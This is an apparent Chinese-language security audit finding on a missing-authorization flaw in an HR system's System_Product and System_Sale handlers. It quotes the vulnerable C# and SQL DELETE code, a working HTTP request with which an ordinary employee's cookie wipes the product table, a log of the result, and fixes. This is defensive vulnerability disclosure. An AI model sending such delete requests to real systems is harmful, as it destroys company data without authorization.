# M-9 `System_Product` / `System_Sale` 无角色检查 → 普通员工清空产品目录

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 7.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`) |
| **漏洞类型** | CWE-862 缺失授权 |
| **前置条件** | 任意已登录账号 |
| **影响** | 删除/篡改公司产品目录与销售配置，影响全部业务 |
| **位置** | `src_HRTL_System/HRTL_System/System_Product.cs`、`System_Sale.cs`（整类） |
| **PCAP** | `pcap/M9-product-delete-no-role.pcapng`（1.9 KB） |
| **执行日志** | `pcap/M9-product-delete-no-role.log` |
| **重放脚本** | `probe_M9.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

两个类都是**完整的增删改查**，且**零角色检查**（`grep -c '"admin"'` = 0）：

```csharp
// System_Product.cs:26-60  Start() 的命令分发
case "Insert":  result = await Set_Insert(Data);  break;
case "Update":  result = await Set_Update(Data);  break;
case "Delete":  result = await Set_Delete(Data);  break;
case "Get_List": ...
case "XLS_In": ...
```

`Get_UserName()` 在这两个文件里**只用于 WebSocket 进度上报**（`System_Product.cs:515/521`），从不参与授权判断。

`Set_Delete`（`System_Product.cs:360-365`）：

```csharp
sql = "DELETE FROM [HR_System_Product_Parameter] WHERE [ProductCode] IN (... WHERE " + Get_Where(hr) + ")";
sql = "DELETE FROM [HR_System_Product_GroupIn]   WHERE [ParentCode] IN (... WHERE " + Get_Where(hr) + ")";
sql = "DELETE FROM [HR_System_Product] WHERE " + Get_Where(hr);
```

`Get_Where` 里没有 `[UserName]` 概念（产品是全公司共享的），所以**任何登录用户都能删任何产品**。

## 2. 利用与证据

```http
POST /AJAX/Data.ashx
Cookie: userToken=emptok        # 普通员工 emp01
FormName=System_Product&Command=Delete
Data={"Search":{"ProductCode":"P001"}}
```

执行日志：

```
-- System_Product 类 admin 引用次数 --
   0
-- 删除前 --
    [('P001', '公司主打产品'), ('P002', '另一产品')]
-- 普通员工提交 System_Product/Delete --
-- 删除后 (全表被清空) --
    []
```

注意实际结果是**整表清空**而非只删 `P001`——`Get_Where` 的 `Search.ProductCode` 过滤未生效/过于宽松，`Delete` 无任何兜底。这使破坏面进一步放大。

## 3. 危害

- **产品目录全表丢失**，所有依赖产品的业务（意向、报价、销售单、发货单）失去基础数据；
- `System_Sale` 同理可清空销售配置；
- 恢复只能靠备份 —— 属于业务连续性事件；
- 相比 M-2（删考勤）影响更广：产品是全公司共享的基础主数据。

## 4. 修复

1. **`System_Product` / `System_Sale` / `System_Search` 的写操作全部 admin-only**；
2. `Delete` 必须校验影响行数：预期删除 1 条却删了 N 条时应回滚并告警；
3. `Get_Where` 的 `ProductCode` 过滤条件需排查为何未收敛到单条（本次表现为整表清空）；
4. 主数据表建议软删除 + 保留历史版本，而非物理 `DELETE`。
